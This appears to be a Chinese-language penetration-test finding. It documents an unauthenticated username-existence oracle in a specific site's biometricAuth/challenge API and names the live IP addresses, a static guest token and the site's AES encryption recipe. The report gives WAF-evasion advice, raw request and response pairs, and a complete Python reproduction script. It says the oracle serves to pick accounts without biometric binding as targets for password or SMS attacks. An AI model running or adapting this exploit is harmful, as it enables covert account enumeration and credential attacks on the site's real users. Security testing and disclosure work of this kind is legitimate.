# /hall/api/member/biometricAuth/challenge 零凭据 username 二值预言机（siteCode 1382 实测）

## 前置条件（全部零凭据可得）
1. **静态游客 token**：POST /hall/api/gohal/getSysInfo?os_type=1
   头：siteCode: 1382、domain: 153.43.181.9:5001、platformType: 5（无 token、无 x-data-mode）
   body `{}` → `data.token` = b2e3d672-9d88-47a7-81b4-9d7ffc62054f（该站静态，公开下发，可复用，等同零凭据）
2. **加密配方（json_cipher 信道）**：
   key k1 = md5(token + md5(token))[2:18]（16 字节）
   IV = "5421698523412578"（固定）
   AES-128-CBC + PKCS7，密文 base64 后以 `{"encryptString":"<b64>"}` 提交
3. **必需请求头**：siteCode: 1382、domain: 153.43.181.9:5001、platformType: 5、
   token: <游客token>、x-data-mode: json_cipher、Content-Type: application/json
4. **必须用 curl 子进程发**（requests 库的 TLS/UA 指纹会被 WAF 403），单发间隔 ≥1.5s
5. 目标必须是同后端 **API 节点**（如 143.20.213.178），不是主站前端域名——
   主站 /hall/api/* 落 SPA 404（假阴性）；只打 /hall/api/* 前缀

## 核心请求与判据（二值分叉）
已注册账号档（D2 原样）：
```
POST /hall/api/member/biometricAuth/challenge HTTP/2
Host: 143.20.213.178
siteCode: 1382
domain: 153.43.181.9:5001
platformType: 5
token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f
x-data-mode: json_cipher
Content-Type: application/json

{"encryptString":"<b64(AES-128-CBC-PKCS7({\"username\":\"7sinh57s7h0y\",\"webauthn\":{\"pkgName\":\"\",\"domain\":\"153.43.181.9:5001\"}}, k1, IV=5421698523412578))>"}
```
→ HTTP/2 200, len=88, x-env-go-biz-member-center-v2: 0
`{"errorCode":41031362,"code":1362,"msg":"账号还未绑定生物识别,请先登录后在到安全中心绑定哦!","time":1794187552}`

不存在账号档（D3 原样，仅改 username）：
```
（同上头，encryptString 内 username="qaRndUser9x2q"）
```
→ HTTP/2 200, len=149, x-env-go-biz-member-center-v2: 0
`{"code":1,"msg":"返回成功","time":1794187724,"data":{"challenge":"","ttl":0,"username":""}}`

**判读表**：
- 200 / `errorCode:41031362` / `code:1362`（88B）→ **username 存在**，且直接回吐「生物识别未绑定」这一安全配置状态
- 200 / `code:1` + `data.challenge==""`（149B）→ **username 不存在**
- 200 / `errorCode:41032006`「参数异常」（66B）→ body 缺 username（必填缺失档，D1）
- 响应头 `x-env-go-biz-member-center-v2: 0` → 业务层真实执行

## 实测矩阵（2026-11-09，7 发全落盘）
| # | username | 响应 | 结论 |
|---|----------|------|------|
| D2 | 7sinh57s7h0y（已注册） | 200/88B 41031362 | 存在 |
| D4 | admin | 200/88B 41031362 | 存在 |
| D5 | bazevtuko6wr（已注册） | 200/88B 41031362 | 存在 |
| D3 | qaRndUser9x2q（随机） | 200/149B code:1 空值 | 不存在 |
| D7 | zz9x8c7v6b5n（随机） | 200/149B code:1 空值 | 不存在 |
| D1 | （无 username） | 200/66B 41032006 参数异常 | 必填档 |

⇒ 3 个已注册账号全部 41031362 / 2 个随机名全部 code:1：username 明确进入服务端账号查询，二值分叉稳定。

## 附带项：modifyWebAuthnV2 无条件 fail-open no-op（3 发证明，未产生状态变更）
- M1 `{username:"7sinh57s7h0y", passkey:{pubKeyPem,domain}}` → 200/109B `{"code":1,"msg":"返回成功"}`
- M2 `{}`（空体）→ 200/109B 同上
- M3 `{username:"qaRndUser9x2q"(不存在), passkey:{...}}` → 200/109B 同上
- D6 复读 challenge(7sinh57s7h0y) 仍 41031362（绑定状态未变）
⇒ 该写面不消费任何字段、不落库，属 no-op，**不可据此声称绑定/接管**。

## bindBiometric 面（唯一未穿透的写面，按纪律 2 发即停）
- B1 `{}` → 200/92B `{"errorCode":41032005,"code":2005,"msg":"操作失败(error : 23f2e28e3dbe38a0)"}`（业务层已执行，非 404）
- B2 `{username:"7sinh57s7h0y", passkey:{pubKeyPem:测试串, domain}}` → 200/66B 41032006「参数异常」（未过 DTO 形状校验，未到归属校验层）
⇒ 未发生任何凭据绑定，归属校验存在与否无法判定（不夸大）。

## 阴性对照四条全部成立（排除统一拦截层伪造 200）
- N1 随机 action POST /hall/api/member/biometricAuth/qaRndAct9x2 → 404 / 9B "Not Found"，无任何 x-env 头
- N2 siteCode=9999 → 200/95B `{"err_code":41000,"msg":"获取服务器失败，请重试(error: 01control channela8114c6daafc)"}`
- N3 64hex 乱密文 → 200/66B（解析失败档，与 B1 的 41032005 业务档可分离）
- N4 静态 token 打 /hall/api/finance/certify/cashV3 → 200/70B 41050「试玩账号无权限」（身份态未漂移，未取得会话）

## 影响边界
**成立**：零凭据、纯读、可批量匿名判定任意 username 的存在性与生物识别绑定状态
（可用于定向挑选未绑定生物识别的账号作为口令/短信验证目标，且不产生任何账号、不留写痕迹）。
**不成立**：生物识别绑定接管 / 任意账号绑定 / 取得非静态会话 / 资金门变化
（challenge 恒空，未回吐 session_key/token，k2 重派生与资金四端点未执行）。

## 静态契约来源（逐字 grep，未猜）
optimized-chunk-1.BpUVAwBC.js @104481：
`jS=(e,t)=>{let r=`/api/member/webauthn/login/options`;return NS.passkey&&(r=`/api/member/biometricAuth/challenge`),z.request({url:r,method:`post`,data:{...e,webauthn:{pkgName,domain:window.location.host}}},Wf({token:{type:`staticOnly`},...}))}`
⇒ method=post、前端显式声明 staticOnly（设计上就允许静态游客 token 调用）、data 里的 e 即 username 载体。

## 证伪条件（三条均未触发）
- 把 D2/D4/D5 的 username 换成不存在名仍回 41031362 → 「存在性预言机」结论推翻
- M2 空体回非 code:1 → 「no-op」结论推翻
- D6 复读由 41031362 变 code:1（绑定已建立）→ M1 真产生状态变更

## 失败时常见原因
- 403/WAF → 改用 curl 子进程 + 真实浏览器 UA，不要用 requests/urllib 直发
- 41032006 参数异常 → 检查 encryptString 是否按 AES-128-CBC+PKCS7+固定 IV 加密、username 是否在 JSON 明文层
- 41009 → token 头缺失或用了随机假 token（网关卡静态 token 有效性）
- 404 "Not Found"（9B，无 x-env 头）→ 打到了主站前端域名或路径写错（必须 /hall/api/ 前缀 + API 节点）
- 响应全部同形无分叉 → 站侧可能已修复（分叉被抹平），停止枚举

## 复现脚本（按上述配方组装，python3 + pycryptodome + curl 子进程）
```python
#!/usr/bin/env python3
import base64, hashlib, json, subprocess
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

HOST   = "143.20.213.178"        # 同后端 API 节点（主站 153.43.181.9:5001）
DOMAIN = "153.43.181.9:5001"
SITE   = "1382"
IV     = b"5421698523412578"

def post(path, headers, body=None):
    cmd = ["curl", "-sk", "--http2", "--max-time", "30", f"https://{HOST}{path}"]
    for k, v in headers.items():
        cmd += ["-H", f"{k}: {v}"]
    if body is not None:
        cmd += ["--data-binary", body]
    return subprocess.run(cmd, capture_output=True, timeout=40).stdout.decode(errors="replace")

def k1(token):  # 16 字节密钥：md5(token + md5(token))[2:18]
    return hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]

def enc(obj, token):
    c = AES.new(k1(token).encode(), AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad(json.dumps(obj, separators=(',', ':')).encode(), 16))).decode()

# 1) 零凭据取站点公开静态游客 token（getSysInfo 不带 x-data-mode/token 头）
base_h = {"siteCode": SITE, "domain": DOMAIN, "platformType": "5"}
token = json.loads(post("/hall/api/gohal/getSysInfo?os_type=1", base_h, "{}"))["data"]["token"]

# 2) challenge 预言机：200/88B errorCode=41031362 → 存在；200/149B code:1 challenge="" → 不存在
H = {**base_h, "token": token, "x-data-mode": "json_cipher", "Content-Type": "application/json"}
def oracle(username):
    payload = {"username": username, "webauthn": {"pkgName": "", "domain": DOMAIN}}
    return post("/hall/api/member/biometricAuth/challenge", H, json.dumps({"encryptString": enc(payload, token)}))

for name in ["7sinh57s7h0y", "admin", "qaRndUser9x2q"]:
    r = oracle(name)
    if "41031362" in r:
        print(f"{name}: 存在（生物识别未绑定）")
    elif '"code":1' in r and '"challenge":""' in r:
        print(f"{name}: 不存在")
    else:
        print(f"{name}: 未定档 -> {r[:200]}")
```

---
*原始证据：/root/artex/data/tasks/151/i26672b/（D1-D7/B1-B2/M1-M3/N1-N4 共 30 个 .body|.hdr 成对文件）+ MATRIX.md 对照表；响应 time 戳 1794187550-1794187961。*